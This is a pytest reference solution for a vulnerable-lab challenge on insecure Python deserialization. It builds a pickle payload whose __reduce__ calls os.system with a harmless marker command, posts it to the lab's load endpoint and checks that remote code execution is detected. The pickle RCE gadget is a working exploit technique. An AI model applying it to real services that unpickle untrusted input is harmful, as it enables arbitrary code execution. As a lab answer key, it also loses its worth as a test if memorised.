"""
Reference solution - insecure deserialization (pickle RCE).

Skipped unless VULNLAB_URL points at a running instance:
    VULNLAB_URL=http://127.0.0.1:8080 pytest tests/test_integration_wave4.py
"""
from __future__ import annotations

import base64
import os
import pickle

import httpx
import pytest

BASE = os.getenv("VULNLAB_URL")
pytestmark = pytest.mark.skipif(not BASE, reason="set VULNLAB_URL to run e2e")


class _Pwn:
    """__reduce__ returns a callable+args that pickle executes on load."""
    def __reduce__(self):
        cmd = "echo -n deser-rce-ok > /tmp/deser_pwned"
        return (os.system, (cmd,))


def test_insecure_deser_rce():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        c.post("/api/labs/insecure-deser-cart/reset")
        payload = base64.b64encode(pickle.dumps(_Pwn())).decode()
        r = c.post("/lab/insecure-deser-cart/load", json={"data": payload})
        assert r.json().get("rce_detected") is True
        assert c.get("/api/labs/insecure-deser-cart/status").json()["solved"] is True
